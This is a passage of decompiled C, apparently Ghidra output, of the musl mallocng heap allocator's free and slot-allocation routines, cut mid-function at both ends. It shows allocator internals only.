      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar3 = *(uint *)(param_1 - 8);
    if ((int)uVar3 < 0x10000) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
  }
  lVar4 = param_1 - (long)(int)(uVar3 << 4);
  uVar1 = *(ulong *)(lVar4 + -0x10);
  if (*(long *)(uVar1 + 0x10) != lVar4 + -0x10) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(byte *)(uVar1 + 0x20) & 0x1f) < uVar2) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x18) >> uVar5 & 1) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x1c) >> uVar5 & 1) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (*(long *)(uVar1 & 0xfffffffffffff000) != __malloc_context) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar5 = *(ushort *)(uVar1 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar5 < 0x30) {
    if ((int)uVar3 < (int)(*(ushort *)(__malloc_size_classes + (ulong)uVar5 * 2) * uVar2)) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if ((int)((uVar2 + 1) * (uint)*(ushort *)(__malloc_size_classes + (ulong)uVar5 * 2)) <=
        (int)uVar3) {
LAB_00105069:
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
  }
  else if ((~*(ushort *)(uVar1 + 0x20) & 0xfc0) != 0) goto LAB_00105069;
  if ((0xfff < *(ulong *)(uVar1 + 0x20)) &&
     (((*(ulong *)(uVar1 + 0x20) & 0xfffffffffffff000) >> 4) - 1 < (ulong)(long)(int)uVar3)) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  return;
}


// ---------------------------------------------------------
// Function: nontrivial_free @ 00105080
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined1  [16] nontrivial_free(undefined1 (*param_1) [16],byte param_2)

{
  byte bVar1;
  long *plVar2;
  undefined1 (*pauVar3) [16];
  ulong uVar4;
  uint uVar5;
  undefined8 uVar6;
  undefined1 (*pauVar7) [16];
  char cVar8;
  long lVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  uint uVar13;
  undefined1 auVar14 [16];
  
  uVar11 = 1 << (param_2 & 0x1f);
  bVar1 = param_1[2][0];
  uVar10 = *(uint *)(param_1[1] + 0xc) | *(uint *)(param_1[1] + 8);
  uVar5 = *(ushort *)param_1[2] >> 6 & 0x3f;
  uVar13 = bVar1 & 0x1f;
  if ((uVar11 + uVar10 != (2 << (bVar1 & 0x1f)) + -1) || ((bVar1 & 0x20) == 0)) {
    if (uVar10 == 0) {
      if (0x2f < uVar5) {
        do {
                    /* WARNING: Do nothing block with infinite loop */
        } while( true );
      }
      if (*(undefined1 (**) [16])(&DAT_001185f0 + (long)(int)uVar5 * 8) == param_1)
      goto LAB_0010511a;
      if (*(long *)(*param_1 + 8) == 0) {
        if (*(long *)*param_1 != 0) {
          do {
                    /* WARNING: Do nothing block with infinite loop */
          } while( true );
        }
        lVar9 = (long)(int)uVar5 + 10;
        plVar2 = (long *)(&__malloc_context)[lVar9];
        if (plVar2 == (long *)0x0) {
          *(undefined1 (**) [16])*param_1 = param_1;
          *(undefined1 (**) [16])(*param_1 + 8) = param_1;
          (&__malloc_context)[lVar9] = param_1;
        }
        else {
          *(long **)(*param_1 + 8) = plVar2;
          lVar9 = *plVar2;
          *(long *)*param_1 = lVar9;
          *(undefined1 (**) [16])(lVar9 + 8) = param_1;
          **(undefined8 **)(*param_1 + 8) = param_1;
        }
        goto LAB_0010511a;
      }
      goto LAB_001050ec;
    }
    goto LAB_0010511a;
  }
  pauVar3 = *(undefined1 (**) [16])(*param_1 + 8);
  if (0x2f < uVar5) {
    if (pauVar3 != (undefined1 (*) [16])0x0) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    goto LAB_00105244;
  }
  uVar4 = *(ulong *)param_1[2];
  if ((bVar1 & 0x1f) == 0) {
    if ((uVar4 < 0x1000) ||
       ((uVar4 & 0xfffffffffffff000) - 0x10 <
        (ulong)(long)(int)((uint)*(ushort *)(__malloc_size_classes + (long)(int)uVar5 * 2) << 4)))
    goto joined_r0x001052f6;
LAB_001051c0:
    lVar9 = (long)(int)uVar5;
    if (param_1 == pauVar3) {
      if (((uVar5 - 7 < 0x20) && (99 < (byte)(&DAT_00118910)[(int)(uVar5 - 7)])) &&
         ((*(ulong *)(&DAT_00118770 + lVar9 * 8) < (ulong)((long)(int)(uVar13 + 1) * 9) ||
          (0x13 < uVar13 + 1)))) {
        if ((uVar10 == 0) && (*(undefined1 (**) [16])(&DAT_001185f0 + lVar9 * 8) != pauVar3)) {
LAB_001050ec:
          do {
                    /* WARNING: Do nothing block with infinite loop */
          } while( true );
        }
LAB_0010511a:
        LOCK();
        *(uint *)(param_1[1] + 0xc) = *(uint *)(param_1[1] + 0xc) | uVar11;
        UNLOCK();
        return ZEXT816(0);
      }
      pauVar7 = *(undefined1 (**) [16])(&DAT_001185f0 + lVar9 * 8);
      goto LAB_00105445;
    }
    if (pauVar3 != (undefined1 (*) [16])0x0) {
      pauVar7 = *(undefined1 (**) [16])(&DAT_001185f0 + lVar9 * 8);
      goto LAB_00105202;
    }
  }
  else {
    if (0xfff < uVar4) goto LAB_001051c0;
joined_r0x001052f6:
    if (pauVar3 == (undefined1 (*) [16])0x0) {
      lVar9 = (long)(int)uVar5;
    }
    else {
      pauVar7 = *(undefined1 (**) [16])(&DAT_001185f0 + (long)(int)uVar5 * 8);
      if (param_1 == pauVar3) {
LAB_00105445:
        *(undefined8 *)(&DAT_001185f0 + (long)(int)uVar5 * 8) = 0;
      }
      else {
LAB_00105202:
        *(undefined1 (**) [16])(*(long *)*param_1 + 8) = pauVar3;
        *(undefined8 *)*pauVar3 = *(undefined8 *)*param_1;
        if (param_1 == *(undefined1 (**) [16])(&DAT_001185f0 + (long)(int)uVar5 * 8)) {
          (&__malloc_context)[(long)(int)uVar5 + 10] = *(undefined8 *)(*param_1 + 8);
        }
      }
      *param_1 = (undefined1  [16])0x0;
      if ((param_1 == pauVar7) &&
         (lVar9 = *(long *)(&DAT_001185f0 + (long)(int)uVar5 * 8), lVar9 != 0)) {
        if (*(int *)(lVar9 + 0x18) != 0) {
          do {
                    /* WARNING: Do nothing block with infinite loop */
          } while( true );
        }
        iVar12 = 2 << (*(byte *)(*(long *)(lVar9 + 0x10) + 8) & 0x1f);
        do {
          uVar10 = *(uint *)(lVar9 + 0x1c);
          LOCK();
          uVar5 = *(uint *)(lVar9 + 0x1c);
          if (uVar10 == uVar5) {
            *(uint *)(lVar9 + 0x1c) = -iVar12 & uVar10;
            uVar5 = uVar10;
          }
          UNLOCK();
        } while (uVar10 != uVar5);
        *(uint *)(lVar9 + 0x18) = iVar12 - 1U & uVar10;
      }
      uVar5 = *(ushort *)param_1[2] >> 6 & 0x3f;
      if (0x2f < uVar5) goto LAB_00105244;
      lVar9 = (long)(int)uVar5;
      uVar13 = (byte)param_1[2][0] & 0x1f;
    }
  }
  *(long *)(&DAT_00118770 + lVar9 * 8) =
       *(long *)(&DAT_00118770 + lVar9 * 8) - (long)(int)(uVar13 + 1);
LAB_00105244:
  if (*(ulong *)param_1[2] < 0x1000) {
    lVar9 = *(long *)param_1[1];
    uVar6 = get_meta(lVar9);
    bVar1 = *(byte *)(lVar9 + -3);
    **(undefined8 **)param_1[1] = 0;
    auVar14 = nontrivial_free(uVar6,bVar1 & 0x1f);
  }
  else {
    cVar8 = DAT_00118930 + '\x01';
    if (DAT_00118930 == -1) {
      cVar8 = '\x01';
      _DAT_001188f0 = (undefined1  [16])0x0;
      _DAT_00118900 = (undefined1  [16])0x0;
    }
    DAT_00118930 = cVar8;
    if (uVar5 - 7 < 0x20) {
      (&DAT_001188f0)[(int)(uVar5 - 7)] = cVar8;
    }
    auVar14._8_8_ = *(ulong *)param_1[2] & 0xfffffffffffff000;
    auVar14._0_8_ = *(undefined8 *)param_1[1];
  }
  *(undefined8 *)param_1[2] = 0;
  *param_1 = (undefined1  [16])0x0;
  param_1[1] = (undefined1  [16])0x0;
  pauVar3 = DAT_001185b0;
  if (DAT_001185b0 == (undefined1 (*) [16])0x0) {
    *(undefined1 (**) [16])*param_1 = param_1;
    *(undefined1 (**) [16])(*param_1 + 8) = param_1;
    DAT_001185b0 = param_1;
  }
  else {
    *(undefined1 (**) [16])(*param_1 + 8) = DAT_001185b0;
    lVar9 = *(long *)*pauVar3;
    *(long *)*param_1 = lVar9;
    *(undefined1 (**) [16])(lVar9 + 8) = param_1;
    **(undefined8 **)(*param_1 + 8) = param_1;
  }
  return auVar14;
}


// ---------------------------------------------------------
// Function: __libc_free @ 00105470
// ---------------------------------------------------------

void __libc_free(long param_1)

{
  char *pcVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  long lVar7;
  long lVar8;
  ulong uVar9;
  int *piVar10;
  uint uVar11;
  undefined1 auVar12 [16];
  
  if (param_1 == 0) {
    return;
  }
  lVar7 = get_meta();
  bVar2 = *(byte *)(param_1 + -3);
  if (((*(byte *)(lVar7 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(lVar7 + 0x20))) {
    lVar8 = (*(ulong *)(lVar7 + 0x20) & 0xfffffffffffff000) - 0x10;
  }
  else {
    lVar8 = (long)(int)((uint)*(ushort *)
                               (__malloc_size_classes +
                               (ulong)(*(ushort *)(lVar7 + 0x20) >> 6 & 0x3f) * 2) << 4);
  }
  pcVar1 = (char *)(lVar8 + *(long *)(lVar7 + 0x10) + 0xc + (ulong)(bVar2 & 0x1f) * lVar8);
  if (bVar2 < 0xa0) {
    uVar9 = (ulong)(bVar2 >> 5);
  }
  else {
    if (bVar2 >> 5 != 5) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar9 = (ulong)*(uint *)(pcVar1 + -4);
    if (uVar9 < 5) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if (pcVar1[-5] != '\0') {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
  }
  if ((ulong)((long)pcVar1 - param_1) < uVar9) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (pcVar1[-uVar9] == '\0') {
    if (*pcVar1 != '\0') {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar11 = 1 << (sbyte)(bVar2 & 0x1f);
    bVar3 = *(byte *)(lVar7 + 0x20);
    *(undefined1 *)(param_1 + -3) = 0xff;
    *(undefined2 *)(param_1 + -2) = 0;
    do {
      uVar4 = *(uint *)(lVar7 + 0x1c);
      uVar6 = *(uint *)(lVar7 + 0x18) | uVar4;
      if ((uVar11 & uVar6) != 0) {
        do {
                    /* WARNING: Do nothing block with infinite loop */
        } while( true );
      }
      if ((uVar4 == 0) || (uVar6 + uVar11 == (2 << (bVar3 & 0x1f)) + -1)) {
        if (DAT_00118503 != '\0') {
          __lock(&__malloc_lock);
        }
        auVar12 = nontrivial_free(lVar7,bVar2 & 0x1f);
        __unlock(&__malloc_lock);
        if (auVar12._8_8_ == 0) {
          return;
        }
        piVar10 = __errno_location();
        iVar5 = *piVar10;
        munmap(auVar12._0_8_,auVar12._8_8_);
        *piVar10 = iVar5;
        return;
      }
      if (DAT_00118503 == '\0') {
        *(uint *)(lVar7 + 0x1c) = uVar11 + uVar4;
        return;
      }
      LOCK();
      uVar6 = *(uint *)(lVar7 + 0x1c);
      if (uVar4 == uVar6) {
        *(uint *)(lVar7 + 0x1c) = uVar11 + uVar4;
        uVar6 = uVar4;
      }
      UNLOCK();
    } while (uVar4 != uVar6);
    return;
  }
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}


// ---------------------------------------------------------
// Function: __malloc_atfork @ 00105640
// ---------------------------------------------------------

void __malloc_atfork(int param_1)

{
  if (param_1 < 0) {
    if (DAT_00118503 == '\0') {
      return;
    }
    __lock(&__malloc_lock);
    return;
  }
  if (param_1 != 0) {
    __malloc_lock = 0;
    return;
  }
  __unlock(&__malloc_lock);
  return;
}


// ---------------------------------------------------------
// Function: __malloc_alloc_meta @ 001056a0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00105863) */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined1 (*) [16] __malloc_alloc_meta(void)

{
  undefined1 (*pauVar1) [16];
  long *plVar2;
  int iVar3;
  int *piVar4;
  void *pvVar5;
  long lVar6;
  long *plVar7;
  undefined1 (*pauVar8) [16];
  long lVar9;
  long in_FS_OFFSET;
  long local_28;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if (DAT_001185a8 == 0) {
    local_28 = (long)&local_28 * 0x41c64e6d;
    lVar9 = *DAT_00118508;
    if (lVar9 != 0) {
      lVar6 = 0x10;
      do {
        if (lVar9 == 0x19) {
          memcpy(&local_28,(void *)(*(long *)((long)DAT_00118508 + lVar6 + -8) + 8),8);
        }
        lVar9 = *(long *)((long)DAT_00118508 + lVar6);
        lVar6 = lVar6 + 0x10;
      } while (lVar9 != 0);
    }
    DAT_001185a8 = 1;
    __malloc_context = local_28;
  }
  pauVar8 = DAT_001185b0;
  if (DAT_001185b0 != (undefined1 (*) [16])0x0) {
    pauVar1 = *(undefined1 (**) [16])(*DAT_001185b0 + 8);
    if (DAT_001185b0 == pauVar1) {
      DAT_001185b0 = (undefined1 (*) [16])0x0;
    }
    else {
      *(undefined1 (**) [16])(*(long *)*DAT_001185b0 + 8) = pauVar1;
      *(undefined8 *)*pauVar1 = *(undefined8 *)*pauVar8;
      if (pauVar8 == DAT_001185b0) {
        DAT_001185b0 = *(undefined1 (**) [16])(*pauVar8 + 8);
      }
    }
    *pauVar8 = (undefined1  [16])0x0;
    goto LAB_00105700;
  }
  if (DAT_001185c0 == 0) {
    if (DAT_001185c8 == 0) {
      if (DAT_00118938 == -1) {
LAB_001059b0:
        lVar9 = 2L << ((byte)DAT_001185d0 & 0x3f);
        pvVar5 = mmap((void *)0x0,lVar9 << 0xc,0,0x22,-1,0);
        if (pvVar5 == (void *)0xffffffffffffffff) goto LAB_00105700;
        plVar7 = (long *)((long)pvVar5 + 0x1000);
        DAT_001185d0 = DAT_001185d0 + 1;
        DAT_001185c8 = lVar9 + -1;
        DAT_001185e8 = plVar7;
        if (((ulong)plVar7 & 0xfff) == 0) goto LAB_001058f0;
        DAT_001185c8 = lVar9 + -2;
      }
      else {
        if (DAT_00118938 == 0) {
          syscall();
          syscall();
LAB_001058c6:
          DAT_00118938 = -1;
          goto LAB_001059b0;
        }
        syscall();
        if (DAT_00118938 != -0xff4) goto LAB_001058c6;
        plVar7 = (long *)0xfffffffffffff00c;
        DAT_00118938 = 0xc;
      }
    }
    else {
      plVar7 = DAT_001185e8;
      if (((ulong)DAT_001185e8 & 0xfff) == 0) {
LAB_001058f0:
        plVar7 = DAT_001185e8;
        iVar3 = mprotect(DAT_001185e8,0x1000,3);
        if ((iVar3 != 0) && (piVar4 = __errno_location(), *piVar4 != 0x26)) goto LAB_00105700;
      }
      DAT_001185c8 = DAT_001185c8 + -1;
    }
    DAT_001185e8 = plVar7 + 0x200;
    plVar2 = plVar7;
    if (DAT_001185e0 != (long *)0x0) {
      DAT_001185e0[1] = (long)plVar7;
      plVar2 = _DAT_001185d8;
    }
    _DAT_001185d8 = plVar2;
    DAT_001185e0 = plVar7;
    *plVar7 = __malloc_context;
    *(undefined4 *)(DAT_001185e0 + 2) = 0x65;
    pauVar8 = (undefined1 (*) [16])(DAT_001185e0 + 3);
    DAT_001185c0 = 100;
  }
  else {
    DAT_001185c0 = DAT_001185c0 + -1;
    pauVar8 = DAT_001185b8;
  }
  DAT_001185b8 = (undefined1 (*) [16])(pauVar8[2] + 8);
  *pauVar8 = (undefined1  [16])0x0;
LAB_00105700:
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return pauVar8;
}


// ---------------------------------------------------------
// Function: alloc_slot @ 00105a60
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

int alloc_slot(uint param_1,long param_2)

{
  byte bVar1;
  ushort uVar2;
  long *plVar3;
  long lVar4;
  bool bVar5;
  bool bVar6;
  undefined1 auVar7 [16];
  uint uVar8;
  int iVar9;
  uint uVar10;
  int iVar11;
  undefined1 (*pauVar12) [16];
  ulong uVar13;
  undefined8 *puVar14;
  long lVar15;
  ulong uVar16;
  undefined1 *puVar17;
  uint uVar18;
  long lVar19;
  ulong uVar20;
  undefined1 (*pauVar21) [16];
  ulong uVar22;
  char cVar23;
  int iVar24;
  ulong uVar25;
  bool bVar26;
  
  uVar25 = (ulong)(int)param_1;
  lVar19 = uVar25 + 10;
  pauVar12 = (undefined1 (*) [16])(&__malloc_context)[lVar19];
  if (pauVar12 != (undefined1 (*) [16])0x0) {
    uVar8 = *(uint *)(pauVar12[1] + 8);
    if (uVar8 == 0) {
      pauVar21 = *(undefined1 (**) [16])(*pauVar12 + 8);
      if (*(int *)(pauVar12[1] + 0xc) == 0) {
        if (pauVar12 == pauVar21) {
          (&__malloc_context)[lVar19] = 0;
        }
        else {
          *(undefined1 (**) [16])(*(long *)*pauVar12 + 8) = pauVar21;
          *(undefined8 *)*pauVar21 = *(undefined8 *)*pauVar12;
          if (pauVar12 == (undefined1 (*) [16])(&__malloc_context)[lVar19]) {
            (&__malloc_context)[lVar19] = *(undefined8 *)(*pauVar12 + 8);
          }
        }
        *pauVar12 = (undefined1  [16])0x0;
        pauVar12 = *(undefined1 (**) [16])(&DAT_001185f0 + uVar25 * 8);
        if (pauVar12 == (undefined1 (*) [16])0x0) goto LAB_00105bd0;
      }
      else {
        (&__malloc_context)[lVar19] = pauVar21;
        pauVar12 = pauVar21;
      }
      uVar8 = *(uint *)(pauVar12[1] + 0xc);
      pauVar21 = pauVar12;
      if (uVar8 == (2 << (pauVar12[2][0] & 0x1f)) - 1U) {
        if ((pauVar12[2][0] & 0x20) != 0) {
          pauVar21 = *(undefined1 (**) [16])(*pauVar12 + 8);
          *(undefined1 (**) [16])(&DAT_001185f0 + uVar25 * 8) = pauVar21;
          uVar8 = *(uint *)(pauVar21[1] + 0xc);
          goto LAB_00105ac9;
        }
      }
      else {
LAB_00105ac9:
        lVar19 = *(long *)pauVar21[1];
        pauVar12 = pauVar21;
        if (((2 << (*(byte *)(lVar19 + 8) & 0x1f)) - 1U & uVar8) == 0) {
          pauVar12 = *(undefined1 (**) [16])(*pauVar21 + 8);
          if (pauVar21 == pauVar12) {
            iVar24 = (*(byte *)(lVar19 + 8) & 0x1f) + 2;
            iVar11 = (uint)*(ushort *)
                            (__malloc_size_classes + (ulong)(*(ushort *)pauVar12[2] >> 6 & 0x3f) * 2
                            ) * 0x10;
            uVar18 = iVar24 * iVar11 + 0x10;
            uVar8 = iVar11 + uVar18;
            uVar18 = uVar18 ^ uVar8 - 1;
            while ((int)uVar18 < 0x1000) {
              iVar24 = iVar24 + 1;
              uVar18 = (uVar8 + iVar11) - 1 ^ uVar8;
              uVar8 = uVar8 + iVar11;
            }
            iVar11 = ((byte)pauVar12[2][0] & 0x1f) + 1;
            if (iVar24 < iVar11) {
              iVar11 = iVar24;
            }
            *(byte *)(lVar19 + 8) = (char)iVar11 - 1U & 0x1f | *(byte *)(lVar19 + 8) & 0xe0;
          }
          else {
            *(undefined1 (**) [16])(&DAT_001185f0 + uVar25 * 8) = pauVar12;
          }
        }
      }
      if (*(int *)(pauVar12[1] + 8) != 0) {
        do {
                    /* WARNING: Do nothing block with infinite loop */
        } while( true );
      }
      iVar24 = 2 << (*(byte *)(*(long *)pauVar12[1] + 8) & 0x1f);
      do {
        uVar8 = *(uint *)(pauVar12[1] + 0xc);
        LOCK();
        uVar18 = *(uint *)(pauVar12[1] + 0xc);
        if (uVar8 == uVar18) {
          *(uint *)(pauVar12[1] + 0xc) = uVar8 & -iVar24;
          uVar18 = uVar8;
        }
        UNLOCK();
      } while (uVar8 != uVar18);
      uVar8 = iVar24 - 1U & uVar8;
      *(uint *)(pauVar12[1] + 8) = uVar8;
      if (uVar8 == 0) {
        do {
                    /* WARNING: Do nothing block with infinite loop */
        } while( true );
      }
      uVar18 = *(ushort *)pauVar12[2] >> 6 & 0x3f;
      if (uVar18 - 7 < 0x20) {
        iVar24 = uVar18 - 7;
        if ((&DAT_00118910)[iVar24] != '\0') {
          (&DAT_00118910)[iVar24] = (&DAT_00118910)[iVar24] + -1;
        }
      }
    }
    uVar18 = -uVar8 & uVar8;
    *(uint *)(pauVar12[1] + 8) = uVar8 - uVar18;
    if (uVar18 != 0) {
      return (int)(char)debruijn32_0[(-uVar18 & uVar18) * 0x76be629 >> 0x1b];
    }
  }
LAB_00105bd0:
  uVar2 = *(ushort *)(__malloc_size_classes + uVar25 * 2);
  pauVar12 = (undefined1 (*) [16])__malloc_alloc_meta();
  if (pauVar12 == (undefined1 (*) [16])0x0) {
    return -1;
  }
  uVar13 = *(ulong *)(&DAT_00118770 + uVar25 * 8);
  uVar20 = (ulong)uVar2 * 0x10;
  if ((int)param_1 < 9) {
    lVar19 = uVar25 * 3;
    uVar8 = (uint)(byte)small_cnt_tab[lVar19];
    if ((uVar13 < (ulong)(long)(int)((uint)(byte)small_cnt_tab[lVar19] * 4)) &&
       (uVar8 = (uint)(byte)small_cnt_tab[lVar19 + 1],
       uVar13 < (ulong)(long)(int)((uint)(byte)small_cnt_tab[lVar19 + 1] * 4))) {
      uVar8 = (uint)(byte)small_cnt_tab[lVar19 + 2];
    }
LAB_00105c56:
    lVar19 = (long)(int)uVar8;
    if (uVar8 != 1) goto LAB_00105c63;
LAB_00105f20:
    if (uVar20 + 0x10 < 0x801) {
      lVar19 = 2;
      uVar8 = 2;
      goto LAB_00105c63;
    }
    uVar22 = 4;
    uVar16 = uVar20;
  }
  else {
    bVar1 = *(byte *)((long)&med_cnt_tab + (ulong)(param_1 & 3));
    uVar8 = (uint)bVar1;
    if ((bVar1 & 1) == 0) {
      do {
        if ((ulong)(long)(int)(uVar8 * 4) <= uVar13) {
          lVar19 = (long)(int)uVar8;
          if (lVar19 * uVar20 < 0x100000) goto LAB_00105c63;
          goto LAB_00105f00;
        }
        uVar8 = (int)uVar8 >> 1;
      } while ((uVar8 & 1) == 0);
    }
    if ((long)(int)uVar8 * uVar20 < 0x100000) goto LAB_00105c56;
LAB_00105f00:
    do {
      uVar8 = (int)uVar8 >> 1;
    } while (0xfffff < (long)(int)uVar8 * uVar20);
    lVar19 = (long)(int)uVar8;
    if (uVar8 == 1) goto LAB_00105f20;
LAB_00105c63:
    uVar16 = uVar20 * lVar19;
    if (uVar16 + 0x10 < 0x801) {
      uVar13 = uVar16 >> 4;
      if (0x90 < uVar16) {
        uVar13 = uVar13 + 1;
        uVar18 = (uint)(uVar13 >> 2) | (uint)(uVar13 >> 1);
        uVar18 = uVar18 | uVar18 >> 2;
        uVar18 = uVar18 | uVar18 >> 4;
        iVar24 = (char)debruijn32_0[(~uVar18 & uVar18 + 1) * 0x76be629 >> 0x1b] * 4;
        iVar11 = iVar24 + -4;
        if (*(ushort *)(__malloc_size_classes + (long)(iVar24 + -3) * 2) < uVar13) {
          iVar11 = iVar24 + -2;
        }
        uVar13 = (ulong)(iVar11 + (uint)(*(ushort *)(__malloc_size_classes + (long)iVar11 * 2) <
                                        uVar13));
      }
      uVar18 = alloc_slot(uVar13,uVar16 + 0xc);
      if (-1 < (int)uVar18) {
        lVar4 = *(long *)(&DAT_001185f0 + (long)(int)uVar13 * 8);
        iVar24 = (uint)*(ushort *)(__malloc_size_classes + (long)(int)uVar13 * 2) * 0x10 + -4;
        if (((*(byte *)(lVar4 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(lVar4 + 0x20))) {
          lVar15 = (*(ulong *)(lVar4 + 0x20) & 0xfffffffffffff000) - 0x10;
        }
        else {
          lVar15 = (long)(int)((uint)*(ushort *)
                                      (__malloc_size_classes +
                                      (ulong)(*(ushort *)(lVar4 + 0x20) >> 6 & 0x3f) * 2) << 4);
        }
        uVar13 = (lVar15 - iVar24) - 4;
        uVar16 = uVar13 >> 4;
        puVar14 = (undefined8 *)(*(long *)(lVar4 + 0x10) + 0x10 + (int)uVar18 * lVar15);
        lVar15 = (long)puVar14 + lVar15 + -4;
        if (*(char *)((long)puVar14 + -3) == '\0') {
          bVar1 = (byte)DAT_001185ac;
        }
        else {
          bVar1 = (char)*(undefined2 *)((long)puVar14 + -2) + 1;
        }
        uVar10 = (uint)bVar1;
        if (*(char *)((long)puVar14 + -4) != '\0') {
          do {
                    /* WARNING: Do nothing block with infinite loop */
          } while( true );
        }
        if (((uVar16 < (ulong)(long)(int)uVar10) &&
            (uVar13 = uVar13 >> 5 | uVar16, uVar13 = uVar13 | uVar13 >> 2,
            uVar10 = uVar10 & ((uint)uVar13 | (uint)(uVar13 >> 4)),
            uVar16 < (ulong)(long)(int)uVar10)) &&
           (uVar10 = (uVar10 - (int)uVar16) - 1, uVar16 < (ulong)(long)(int)uVar10)) {
          do {
                    /* WARNING: Do nothing block with infinite loop */
          } while( true );
        }
        if (uVar10 != 0) {
          *(short *)((long)puVar14 + -2) = (short)uVar10;
          *(undefined1 *)((long)puVar14 + -3) = 0xe0;
          puVar14 = (undefined8 *)((long)puVar14 + (long)(int)(uVar10 << 4));
          *(undefined1 *)((long)puVar14 + -4) = 0;
        }
        lVar4 = *(long *)(lVar4 + 0x10);
        *(char *)((long)puVar14 + -3) = (char)uVar18;
        *(short *)((long)puVar14 + -2) = (short)((ulong)((long)puVar14 + (-0x10 - lVar4)) >> 4);
        cVar23 = '\0';
        iVar24 = ((int)lVar15 - (int)puVar14) - iVar24;
        if (iVar24 != 0) {
          *(undefined1 *)(lVar15 + -iVar24) = 0;
          if (iVar24 < 5) {
            uVar18 = (uint)*(byte *)((long)puVar14 + -3);
            cVar23 = (char)iVar24 * ' ';
          }
          else {
            *(int *)(lVar15 + -4) = iVar24;
            cVar23 = -0x60;
            *(undefined1 *)(lVar15 + -5) = 0;
            uVar18 = (uint)*(byte *)((long)puVar14 + -3);
          }
        }
        puVar17 = (undefined1 *)((long)puVar14 + 0xc);
        *(byte *)((long)puVar14 + -3) = ((byte)uVar18 & 0x1f) + cVar23;
        *(ulong *)pauVar12[2] = *(ulong *)pauVar12[2] & 0xfff;
        *(byte *)((long)puVar14 + -3) = *(byte *)((long)puVar14 + -3) & 0x1f | 0xc0;
        iVar24 = 0;
        do {
          iVar24 = iVar24 + 1;
          *puVar17 = 0;
          puVar17 = puVar17 + uVar20;
        } while (iVar24 <= (int)uVar8);
        iVar11 = uVar8 - 1;
        iVar24 = iVar11;
        goto LAB_00105de0;
      }
      *(undefined8 *)pauVar12[2] = 0;
      *pauVar12 = (undefined1  [16])0x0;
      pauVar12[1] = (undefined1  [16])0x0;
      if (DAT_001185b0 == (undefined1 (*) [16])0x0) {
        *(undefined1 (**) [16])*pauVar12 = pauVar12;
        *(undefined1 (**) [16])(*pauVar12 + 8) = pauVar12;
        DAT_001185b0 = pauVar12;
        return -1;
      }
      goto LAB_00106343;
    }
    uVar22 = (ulong)(int)(uVar8 * 4);
  }
  uVar18 = param_1 - 7;
  if (uVar18 < 0x20) {
    bVar1 = (&DAT_00118910)[(int)uVar18];
    bVar5 = 99 < bVar1;
    bVar6 = bVar1 < 100;
    if (((&DAT_001188f0)[(int)uVar18] != 0) &&
       ((int)((uint)DAT_00118930 - (uint)(byte)(&DAT_001188f0)[(int)uVar18]) < 10)) {
      cVar23 = bVar1 + 1;
      if (0x62 < bVar1) {
        cVar23 = -0x6a;
      }
      (&DAT_00118910)[(int)uVar18] = cVar23;
    }
  }
  else {
    bVar6 = true;
    bVar5 = false;
  }
  bVar26 = DAT_00118930 == 0xff;
  DAT_00118930 = DAT_00118930 + 1;
  if (bVar26) {
    DAT_00118930 = 1;
    _DAT_001188f0 = (undefined1  [16])0x0;
    _DAT_00118900 = (undefined1  [16])0x0;
  }
  if ((uVar25 & 1) == 0) {
    if ((int)param_1 < 0x20) {
      uVar13 = uVar13 + *(long *)(&DAT_00118770 + (long)(int)(param_1 + 1) * 8);
      if (uVar22 <= uVar13) goto LAB_00105cf7;
LAB_00105cee:
      if (!bVar6) goto LAB_00105cf7;
      if ((param_1 & 3) == 2) {
        if (0x4000 < uVar16) goto LAB_00106483;
        goto LAB_00105cf7;
      }
      if (uVar16 < 0x8001) {
        if (uVar16 < 0x2001) goto LAB_00105cf7;
        bVar6 = true;
        lVar19 = 5;
        uVar8 = 5;
      }
      else {
LAB_00106483:
        bVar6 = true;
        lVar19 = 3;
        uVar8 = 3;
      }
    }
    else {
      if (uVar13 < uVar22) goto LAB_00105cee;
LAB_00105cf7:
      lVar19 = (long)(int)uVar8;
      bVar6 = uVar8 < 8;
    }
    uVar16 = lVar19 * uVar20 + 0x10 + (ulong)(-(int)(lVar19 * uVar20) - 0x10U & 0xfff);
    if ((!bVar5) && (bVar6)) goto LAB_00105d25;
  }
  else {
    if (((uVar22 <= uVar13) || (!bVar6)) || (((param_1 & 3) != 1 || (uVar16 < 0x8001))))
    goto LAB_00105cf7;
    lVar19 = (ulong)uVar2 * 0x20;
    uVar8 = 2;
    uVar16 = lVar19 + 0x10 + (ulong)(-(int)lVar19 - 0x10U & 0xfff);
LAB_00105d25:
